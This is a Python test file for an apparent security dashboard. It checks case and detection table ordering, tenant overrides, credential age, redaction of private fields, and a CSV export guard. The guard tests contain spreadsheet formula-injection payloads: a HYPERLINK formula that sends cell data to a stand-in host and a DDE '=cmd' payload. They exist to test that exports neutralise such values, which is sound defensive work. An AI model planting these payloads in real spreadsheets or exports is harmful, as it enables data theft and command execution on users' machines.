from app import db, views
from tests.conftest import NOW


def test_cases_table_order_and_window(filled):
    df = views.cases(filled, NOW)
    assert list(df["Case ID"]) == ["c2", "c1", "c3", "c5", "c6"]   # managed first, open, severity, oldest
    assert "c4" not in set(df["Case ID"])                         # closed 20 days ago: left off
    assert set(df[df["Case ID"].isin(["c1", "c2"])]["Group"]) == {"Managed"}
    assert set(df[df["Case ID"] == "c5"]["Group"]) == {"Monitor only"}


def test_override_and_hide_change_tables(filled):
    db.save_tenant_setting(filled, "t-term-mdr", False, "managed", "tester")
    db.save_tenant_setting(filled, "t-flex-edr", True, "auto", "tester")
    df = views.cases(filled, NOW)
    assert set(df[df["Case ID"] == "c5"]["Group"]) == {"Managed"}
    assert "c6" not in set(df["Case ID"])
    assert views.left_off(filled)["hidden"] == 1
    t = views.tenant_table(filled).set_index("tenant_id")
    assert t.loc["t-term-mdr", "Automatic"] == "Monitor only" and t.loc["t-term-mdr", "managed"]


def test_detections_table_severity_names_and_private_fields(filled):
    df = views.detections(filled, NOW)
    assert list(df["Severity"]) == ["critical", "high", "medium", "low", "critical"]
    assert df.iloc[-1]["Group"] == "Monitor only"                 # firewall-only customer after managed ones
    text = df.to_csv()
    assert "secret-user" not in text and "secret-cmd" not in text


def test_credential_age():
    import datetime as dt
    days, msg = views.credential_age("2024-01-15", dt.date(2026, 12, 1))
    assert days == 45 and "2027-01-15" in msg
    assert views.credential_age("", None)[0] is None


def test_csv_guard_covers_every_text_column():
    import pandas as pd
    df = pd.DataFrame({"Case": ['=HYPERLINK("http://x/?"&A1,"x")', "+1", "-2", "@SUM(A1)", "\tx", "fine"],
                       "By": ["=cmd|' /C calc'!A0", "a", "b", "c", "d", "e"],
                       "Count": [1, 2, 3, 4, 5, 6]})
    assert not (df["Case"].dtype == object)          # pandas 3 string type: the old guard missed this
    out = views.safe_csv(df)
    lines = out.splitlines()
    assert lines[1].startswith("\"'=HYPERLINK") and "'=cmd" in lines[1]
    for start in ("'+1", "'-2", "'@SUM"):
        assert start in out
    assert "fine" in out and ",6" in out


def test_csv_guard_on_real_case_table(filled):
    out = views.safe_csv(views.cases(filled))
    import re
    assert "'=HYPERLINK" in out
    assert not any(re.search(r'(^|,)"?[=+@-]', line) for line in out.splitlines())


def test_csv_guard_covers_column_names():
    import pandas as pd
    out = views.safe_csv(pd.DataFrame({"=HYPERLINK(1)": [1], "-Score": [2]}))
    assert out.splitlines()[0] == "'=HYPERLINK(1),'-Score"
